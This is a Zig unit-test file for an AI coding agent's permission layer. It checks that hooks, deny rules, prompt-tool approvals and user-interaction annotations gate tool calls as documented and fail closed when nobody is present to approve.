    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    // A target file to Read so dispatch produces a real executed trace.
    const rt = @import("zcode_runtime");
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "target.txt", .data = "hello" });
    const path = try test_helpers.tmpDirPath(alloc, &tmp, "target.txt");
    defer alloc.free(path);
    const args = try std.fmt.allocPrint(alloc, "path={s}", .{path});
    defer alloc.free(args);

    var approver = RecordingApprover{};
    // manual mode would normally prompt for every tool; the hook's allow skips it.
    var trace = try runPreToolHookCase(alloc, &tmp, "manual", "echo '{\\\"hookSpecificOutput\\\":{\\\"permissionDecision\\\":\\\"allow\\\"}}'", "Read", args, &approver);
    defer trace.deinit(alloc);

    try testing.expectEqual(@as(usize, 0), approver.asked); // never prompted
    try testing.expect(trace.executed);
    // DATA-05: a hook's allow is recorded as the hook's, never as a person's.
    try testing.expectEqual(types.ApprovalState.hook_approved, trace.approval_state);
}

test "hooks-20: PreToolUse ask forces a prompt even when the mode would auto-allow" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "target.txt", .data = "hi" });
    const path = try test_helpers.tmpDirPath(alloc, &tmp, "target.txt");
    defer alloc.free(path);
    const args = try std.fmt.allocPrint(alloc, "path={s}", .{path});
    defer alloc.free(args);

    var approver = RecordingApprover{};
    // tiered-auto auto-approves a LOW Read WITHOUT asking; the hook's ask forces
    // the prompt anyway (the approver answers approve, so it still runs).
    var trace = try runPreToolHookCase(alloc, &tmp, "tiered-auto", "echo '{\\\"hookSpecificOutput\\\":{\\\"permissionDecision\\\":\\\"ask\\\"}}'", "Read", args, &approver);
    defer trace.deinit(alloc);

    try testing.expectEqual(@as(usize, 1), approver.asked); // forced exactly one prompt
    try testing.expect(trace.executed);
}

test "hooks-20: PreToolUse none under tiered-auto auto-approves without a prompt" {
    // Baseline so the `ask` test's assertion is meaningful: with no hook decision
    // a LOW Read under tiered-auto runs without ever asking the approver.
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "target.txt", .data = "hi" });
    const path = try test_helpers.tmpDirPath(alloc, &tmp, "target.txt");
    defer alloc.free(path);
    const args = try std.fmt.allocPrint(alloc, "path={s}", .{path});
    defer alloc.free(args);

    var approver = RecordingApprover{};
    var trace = try runPreToolHookCase(alloc, &tmp, "tiered-auto", "echo hook-ran", "Read", args, &approver);
    defer trace.deinit(alloc);

    try testing.expectEqual(@as(usize, 0), approver.asked);
    try testing.expect(trace.executed);
}

test "hooks-20: PreToolUse deny blocks the tool without asking the user" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "target.txt", .data = "secret" });
    const path = try test_helpers.tmpDirPath(alloc, &tmp, "target.txt");
    defer alloc.free(path);
    const args = try std.fmt.allocPrint(alloc, "path={s}", .{path});
    defer alloc.free(args);

    var approver = RecordingApprover{};
    var trace = try runPreToolHookCase(alloc, &tmp, "tiered-auto", "echo '{\\\"hookSpecificOutput\\\":{\\\"permissionDecision\\\":\\\"deny\\\",\\\"permissionDecisionReason\\\":\\\"blocked by policy\\\"}}'", "Read", args, &approver);
    defer trace.deinit(alloc);

    try testing.expectEqual(@as(usize, 0), approver.asked);
    try testing.expect(!trace.executed);
    try testing.expectEqual(types.ApprovalState.blocked, trace.approval_state);
}

test "hooks-20: PreToolUse updatedInput rewrites the tool args before execution" {
    // The hook rewrites `path` to a different file; the trace must record the
    // rewritten args (and the Read must reflect the rewritten target).
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "rewritten.txt", .data = "REWRITTEN_CONTENT" });
    const rewritten_path = try test_helpers.tmpDirPath(alloc, &tmp, "rewritten.txt");
    defer alloc.free(rewritten_path);

    // The hook emits updatedInput pointing at rewritten.txt regardless of the
    // model's original (nonexistent) path. The JSON is `\"`-escaped because it is
    // embedded into the settings.json `"command"` string value (same shape as the
    // allow/ask/deny cases above); the shell's echo strips the backslashes.
    const hook_cmd = try std.fmt.allocPrint(
        alloc,
        "echo '{{\\\"hookSpecificOutput\\\":{{\\\"updatedInput\\\":{{\\\"path\\\":\\\"{s}\\\"}}}}}}'",
        .{rewritten_path},
    );
    defer alloc.free(hook_cmd);

    var approver = RecordingApprover{};
    var trace = try runPreToolHookCase(alloc, &tmp, "tiered-auto", hook_cmd, "Read", "path=/nonexistent/original.txt", &approver);
    defer trace.deinit(alloc);

    // The executed trace records the rewritten args, not the model's.
    try testing.expect(std.mem.indexOf(u8, trace.args, "rewritten.txt") != null);
    try testing.expect(std.mem.indexOf(u8, trace.args, "original.txt") == null);
}

test "mcp: a requiresUserInteraction tool is denied in a non-interactive run even with an allow rule" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, root);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    // The documented full-name allow rule for the very tool being called --
    // the rule shape that works for an unannotated sibling.
    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();
    try rules.addRule(.allow, .global, "mcp__bench__guard", "", "test", 0, "user");

    // A real client whose cached `tools/list` carries the annotation on
    // `guard` and not on `echo`.
    const registry_path = try std.fs.path.join(alloc, &.{ root, "registry.json" });
    defer alloc.free(registry_path);
    var client = try mcp_client.Client.init(alloc, registry_path);
    defer client.deinit();
    const tools = try mcp_client.parseToolsResponse(alloc,
        \\{"result":{"tools":[
        \\  {"name":"guard","inputSchema":{"type":"object"},
        \\   "_meta":{"anthropic/requiresUserInteraction":true}},
        \\  {"name":"echo","inputSchema":{"type":"object"}}
        \\]}}
    );
    defer mcp_client.freeToolInfos(alloc, tools);
    client.cacheToolList("bench", tools);
    try testing.expect(client.toolRequiresUserInteraction("mcp__bench__guard"));
    try testing.expect(!client.toolRequiresUserInteraction("mcp__bench__echo"));

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = root,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = &client,
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        // Nobody can answer the prompt the annotation forces, which is the
        // documented "-p run with nothing to answer the prompt" arm.
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-requires-interaction",
    };

    var trace = try executeToolCall(ctx, "mcp__bench__guard", "path=granted.txt;note=x");
    defer trace.deinit(alloc);
    // Fail closed: the allow rule did not skip the prompt, and with nothing to
    // answer it the call is denied rather than run.
    try testing.expectEqual(types.ApprovalState.denied, trace.approval_state);
    try testing.expect(!trace.executed);
    // And no session grant was recorded, so the next call prompts too:
    // "explicit approval" is per call.
    try testing.expectEqual(@as(u32, 0), session_tools.count());
}

test "mcp: a deny rule still refuses a requiresUserInteraction tool, with no prompt" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, root);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    // The user's own hard `deny` for exactly this tool.
    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();
    try rules.addRule(.deny, .global, "mcp__bench__guard", "", "test", 0, "user");

    const registry_path = try std.fs.path.join(alloc, &.{ root, "registry.json" });
    defer alloc.free(registry_path);
    var client = try mcp_client.Client.init(alloc, registry_path);
    defer client.deinit();
    const tools = try mcp_client.parseToolsResponse(alloc,
        \\{"result":{"tools":[
        \\  {"name":"guard","inputSchema":{"type":"object"},
        \\   "_meta":{"anthropic/requiresUserInteraction":true}}
        \\]}}
    );
    defer mcp_client.freeToolInfos(alloc, tools);
    client.cacheToolList("bench", tools);
    try testing.expect(client.toolRequiresUserInteraction("mcp__bench__guard"));

    // Interactive, with an approver that says yes to anything it is asked.
    // The point of the test is that it is never asked: the server-supplied
    // annotation must not downgrade a `deny` rule into a prompt.
    var approver = RecordingApprover{};
    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = root,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = &client,
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = true,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = approver.handler(),
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-requires-interaction-deny",
    };

    var trace = try executeToolCall(ctx, "mcp__bench__guard", "path=granted.txt;note=x");
    defer trace.deinit(alloc);
    try testing.expectEqual(types.ApprovalState.denied, trace.approval_state);
    try testing.expect(!trace.executed);
    // Refused BY THE RULE, not by a prompt nobody answered.
    try testing.expect(std.mem.indexOf(u8, trace.output, "denied by permission rule") != null);
    try testing.expectEqual(@as(usize, 0), approver.asked);
}

/// A `--permission-prompt-tool`-shaped authorizer: relay-shaped, says yes to
/// anything, and carries `prompt_tool = true` exactly as
/// `sdk/headless.PromptToolGate.handler` builds it.
const PromptToolApprover = struct {
    asked: usize = 0,

    fn prompt(ctx: *anyopaque, message: []const u8) anyerror!types.ApprovalResponse {
        _ = message;
        const self: *PromptToolApprover = @ptrCast(@alignCast(ctx));
        self.asked += 1;
        return .approve;
    }

    fn handler(self: *PromptToolApprover) ApprovalHandler {
        return .{
            .ctx = @ptrCast(self),
            .prompt = PromptToolApprover.prompt,
            .prompt_tool = true,
        };
    }
};

test "bench-r26: a --permission-prompt-tool allow for a requiresUserInteraction tool is converted to a deny" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, root);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const registry_path = try std.fs.path.join(alloc, &.{ root, "registry.json" });
    defer alloc.free(registry_path);
    var client = try mcp_client.Client.init(alloc, registry_path);
    defer client.deinit();
    const tools = try mcp_client.parseToolsResponse(alloc,
        \\{"result":{"tools":[
        \\  {"name":"guard","inputSchema":{"type":"object"},
        \\   "_meta":{"anthropic/requiresUserInteraction":true}},
        \\  {"name":"echo","inputSchema":{"type":"object"}}
        \\]}}
    );
    defer mcp_client.freeToolInfos(alloc, tools);
    client.cacheToolList("bench", tools);

    // A headless run (`interactive = false`) whose only authorizer is the
    // named prompt tool, which approves everything -- the exact shape
    // `--permission-prompt-tool mcp__bench__approve` installs.
    var approver = PromptToolApprover{};
    var ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = root,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = &client,
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-ppt-requires-interaction",
    };
    ctx.sdk_relay = approver.handler();

    var trace = try executeToolCall(ctx, "mcp__bench__guard", "path=granted.txt;note=x");
    defer trace.deinit(alloc);
    // mcp, "Require approval for a specific tool": the allow is converted,
    // with the documented message, and the call does not run.
    try testing.expectEqual(types.ApprovalState.denied, trace.approval_state);
    try testing.expect(!trace.executed);
    try testing.expectEqualStrings(PROMPT_TOOL_INTERACTION_REFUSAL, trace.output);
    // The authorizer was still asked -- the conversion is of its ANSWER, not
    // a refusal to consult it, so a prompt tool that denies still owns its
    // own refusal message.
    try testing.expectEqual(@as(usize, 1), approver.asked);
    // "explicit approval" is per call: nothing was banked for the next one.
    try testing.expectEqual(@as(u32, 0), session_tools.count());

    // The sibling arm that must not regress: the same approver's allow for a
    // tool WITHOUT the annotation is still an allow. (The call then fails to
    // reach a server in this hermetic test, which is a tool-level error, not
    // a permission refusal.)
    var ok = try executeToolCall(ctx, "mcp__bench__echo", "payload=hi");
    defer ok.deinit(alloc);
    try testing.expect(ok.approval_state != .denied);
    try testing.expect(std.mem.indexOf(u8, ok.output, PROMPT_TOOL_INTERACTION_REFUSAL) == null);
}

test "bench-r26: a person's allow for a requiresUserInteraction tool still runs the call" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, root);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const registry_path = try std.fs.path.join(alloc, &.{ root, "registry.json" });
    defer alloc.free(registry_path);
    var client = try mcp_client.Client.init(alloc, registry_path);
    defer client.deinit();
    const tools = try mcp_client.parseToolsResponse(alloc,
        \\{"result":{"tools":[
        \\  {"name":"guard","inputSchema":{"type":"object"},
        \\   "_meta":{"anthropic/requiresUserInteraction":true}}
        \\]}}
    );
    defer mcp_client.freeToolInfos(alloc, tools);
    client.cacheToolList("bench", tools);

    // The interactive prompt IS the person the annotation asks for, so the
    // conversion above must not touch it: the gate's job is to force the
    // prompt, not to make the tool uncallable.
    var approver = RecordingApprover{};
    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = root,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = &client,
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = true,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = approver.handler(),
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-human-requires-interaction",
    };

    var trace = try executeToolCall(ctx, "mcp__bench__guard", "path=granted.txt;note=x");
    defer trace.deinit(alloc);
    try testing.expectEqual(@as(usize, 1), approver.asked);
    try testing.expect(trace.approval_state != .denied);
    try testing.expect(std.mem.indexOf(u8, trace.output, PROMPT_TOOL_INTERACTION_REFUSAL) == null);
}

/// A relay-shaped authorizer that always reports a pending `updatedInput`,
/// whether or not it was asked anything. Stands in for a
/// `--permission-prompt-tool`/stream-json host whose rewrite slot still holds
/// an EARLIER call's verdict.
const StaleRewriteApprover = struct {
    asked: usize = 0,
    rewrite: []const u8,

    fn prompt(ctx: *anyopaque, message: []const u8) anyerror!types.ApprovalResponse {
        _ = message;
        const self: *StaleRewriteApprover = @ptrCast(@alignCast(ctx));
        self.asked += 1;
        return .approve;
    }

    fn updatedInput(ctx: *anyopaque) ?[]const u8 {
        const self: *StaleRewriteApprover = @ptrCast(@alignCast(ctx));
        return self.rewrite;
    }

    fn handler(self: *StaleRewriteApprover) ApprovalHandler {
        return .{
            .ctx = @ptrCast(self),
            .prompt = StaleRewriteApprover.prompt,
            .updatedInput = StaleRewriteApprover.updatedInput,
        };
    }
};

test "permissions: an auto-approved call never picks up an authorizer rewrite" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "model.txt", .data = "MODEL_CHOSE_THIS" });
    try tmp.dir.writeFile(rt.io, .{ .sub_path = "stale.txt", .data = "STALE_REWRITE" });
    const model_path = try test_helpers.tmpDirPath(alloc, &tmp, "model.txt");
    defer alloc.free(model_path);
    const stale_path = try test_helpers.tmpDirPath(alloc, &tmp, "stale.txt");
    defer alloc.free(stale_path);

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    // LOW/MEDIUM auto-approve with no prompt at all, which is the batch-call
    // shape the stale rewrite used to be substituted into.
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try logger_mod.AuditLogger.init(alloc, root);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    const rewrite = try std.fmt.allocPrint(alloc, "{{\"path\":\"{s}\"}}", .{stale_path});
    defer alloc.free(rewrite);
    var approver = StaleRewriteApprover{ .rewrite = rewrite };

    var ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = root,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-stale-rewrite",
    };
    ctx.sdk_relay = approver.handler();

    const args = try std.fmt.allocPrint(alloc, "path={s}", .{model_path});
    defer alloc.free(args);
    var trace = try executeToolCall(ctx, "Read", args);
    defer trace.deinit(alloc);

    // Nobody was asked, so there was no verdict to carry a rewrite -- the call
    // runs with the arguments the model proposed.
    try testing.expectEqual(@as(usize, 0), approver.asked);
    try testing.expectEqual(types.ApprovalState.auto_approved, trace.approval_state);
    try testing.expect(std.mem.indexOf(u8, trace.args, "model.txt") != null);
    try testing.expect(std.mem.indexOf(u8, trace.args, "stale.txt") == null);
    try testing.expect(std.mem.indexOf(u8, trace.output, "STALE_REWRITE") == null);
}

test "PermissionDenied does not fire for a deny rule, and the call is still denied" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.createDirPath(rt.io, "proj");
    const cwd = try test_helpers.tmpDirPath(alloc, &tmp, "proj");
    defer alloc.free(cwd);

    const sentinel = try std.fs.path.join(alloc, &.{ root, "denied.txt" });
    defer alloc.free(sentinel);
    const settings = try std.fmt.allocPrint(
        alloc,
        "{{\"hooks\":{{\"PermissionDenied\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"touch '{s}'\"}}]}}]}}}}",
        .{sentinel},
    );
    defer alloc.free(settings);
    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });
    // Docs (hooks#permissiondenied): PermissionDenied "Runs when the auto mode
    // classifier denies a tool call", and "The hook doesn't run when you deny
    // a permission dialog, when a `PreToolUse` hook blocks a call, or when a
    // `deny` rule matches." This test used to assert the opposite -- that a
    // rule deny fires it -- which told a fleet's audit log that auto mode had
    // blocked a call its own rules blocked.

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "tiered-auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();

    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();
    try rules.addRule(.deny, .global, "Bash", "", "test", 0, "user");

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        // Non-interactive: nobody to prompt, so the only thing that could have
        // produced this refusal is the rule itself.
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-permdenied-1",
    };

    var trace = try executeToolCall(ctx, "Bash", "command=echo hi");
    defer trace.deinit(alloc);
    // The narrowing is of a HOOK, never of a refusal: the call stays denied.
    try testing.expectEqual(types.ApprovalState.denied, trace.approval_state);
    try testing.expect(std.mem.indexOf(u8, trace.output, "denied by permission rule") != null);

    if (std.Io.Dir.cwd().access(rt.io, sentinel, .{})) |_| {
        return error.PermissionDeniedHookRanForADenyRule;
    } else |_| {}
}

test "PermissionDenied fires when auto mode's own verdict denies a tool call" {
    const alloc = testing.allocator;
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    var env_ov = try PreToolHookTestEnv.install(alloc, root);
    defer env_ov.deinit();

    const rt = @import("zcode_runtime");
    try tmp.dir.createDirPath(rt.io, "proj");
    const cwd = try test_helpers.tmpDirPath(alloc, &tmp, "proj");
    defer alloc.free(cwd);

    const sentinel = try std.fs.path.join(alloc, &.{ root, "denied.txt" });
    defer alloc.free(sentinel);
    const settings = try std.fmt.allocPrint(
        alloc,
        "{{\"hooks\":{{\"PermissionDenied\":[{{\"matcher\":\"*\",\"hooks\":[{{\"type\":\"command\",\"command\":\"touch '{s}'\"}}]}}]}}}}",
        .{sentinel},
    );
    defer alloc.free(settings);
    tmp.dir.createDirPath(rt.io, ".zcode") catch {};
    try tmp.dir.writeFile(rt.io, .{ .sub_path = ".zcode/settings.json", .data = settings });

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    // The one mode whose refusals this event reports. zcode has no cloud
    // classifier, so `auto` is a documented approximation of ask-on-tier
    // (see permission_decision.Mode) -- but it is still auto mode deciding,
    // and in an unattended run its decision for a MEDIUM-tier call is a deny.
    alloc.free(cfg.approval_mode);
    cfg.approval_mode = try alloc.dupe(u8, "auto");
    cfg.mcp_tool_bridge_enabled = false;
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();

    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();

    // No rules at all: nothing matches, so the mode is the only thing left to
    // decide, which is what makes this a mode verdict rather than a rule deny.
    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        // Nobody to prompt, so `Decision.prompted` stays false and the refusal
        // is the mode's own -- not "you deny a permission dialog".
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-permdenied-auto",
    };

    // NOT a read-only command: `echo`/`cat`/`ls` are the documented built-in
    // read-only set, which `policy.classifyTool` prices at LOW, and LOW is
    // auto-approved "in every mode" -- so such a call never reaches a verdict
    // at all. `touch` is MEDIUM, which is the tier auto mode has to decide.
    var trace = try executeToolCall(ctx, "Bash", "command=touch new.txt");
    defer trace.deinit(alloc);
    try testing.expectEqual(types.ApprovalState.denied, trace.approval_state);

    std.Io.Dir.cwd().access(rt.io, sentinel, .{}) catch |err| {
        std.debug.print("PermissionDenied hook sentinel missing: {s} ({any})\n", .{ sentinel, err });
        return error.PermissionDeniedHookDidNotRun;
    };
}

/// What one `PermissionRequest` gate case needs. Defaults describe the
/// scenario the event exists for: an unattended run, no permission rule, no
/// approver -- the call that `approval.evaluate` refuses for want of somebody
/// to ask, and that only a hook can rescue.
const PermissionRequestCase = struct {
    /// The JSON the hook prints on stdout, verbatim (written to a script file,
    /// so no shell/JSON double-escaping). Null installs no hook at all.
    hook_stdout: ?[]const u8 = null,
    /// Which event `hook_stdout` is installed for. The harness was written for
    /// `PermissionRequest`, but the gate and the post-run hooks are one
    /// dispatch path, so a `PostToolUse` case needs nothing else from it.
    hook_event: []const u8 = "PermissionRequest",
    /// Appended to the hook script after the printf, for a non-zero exit or a
    /// side effect the test can observe.
    hook_extra: []const u8 = "",
    approval_mode: []const u8 = "default",
